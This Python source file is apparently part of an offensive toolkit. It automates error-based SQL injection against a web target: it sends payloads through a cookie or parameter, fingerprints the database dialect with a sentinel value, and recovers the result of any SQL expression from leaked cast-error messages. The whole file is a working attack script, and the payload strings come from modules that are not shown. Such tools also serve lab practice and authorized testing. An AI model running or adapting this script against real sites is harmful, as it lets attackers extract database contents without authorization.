#!/usr/bin/env python3
from __future__ import annotations

import argparse
import re
import sys
from typing import Callable

from ..client import Target, base_parser
from . import vectors
from .dialects import CANDIDATES, Dialect

Inject = Callable[[str], str]
Leak = Callable[[str], "str | None"]

SENTINEL = "ZZdetectZZ"


def _make_leak(inject: Inject, dialect: Dialect) -> Leak:
    pattern = re.compile(dialect.leak_re)

    def leak(expr: str) -> str | None:
        cast = dialect.error_cast.format(expr=expr)
        payload = vectors.ERROR_LEAK.format(cast=cast, comment=dialect.comment)
        m = pattern.search(inject(payload))
        return m.group(1) if m else None
    return leak


def _detect(inject: Inject) -> tuple[Dialect, Leak] | tuple[None, None]:
    for dialect in CANDIDATES:
        if dialect.error_cast is None or dialect.leak_re is None:
            continue
        leak = _make_leak(inject, dialect)
        if leak(f"'{SENTINEL}'") == SENTINEL:
            return dialect, leak
    return None, None


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/")
    ap.add_argument("--cookie", default="TrackingId")
    ap.add_argument("--param")
    ap.add_argument("--expr", default=vectors.DEFAULT_EXPR)
    args = ap.parse_args()
    with Target.from_url(args.url, session=args.session) as target:
        def inject(payload: str) -> str:
            return vectors.send(target, args, payload).text

        dialect, leak = _detect(inject)
        if dialect is None:
            sys.exit("could not fingerprint a cast-error dialect; check injection point")
        print("dialect:", dialect.name)
        value = leak(args.expr)
        if value is None:
            sys.exit("no error message leaked; check injection point")
        print("recovered:", value)


if __name__ == "__main__":
    main()
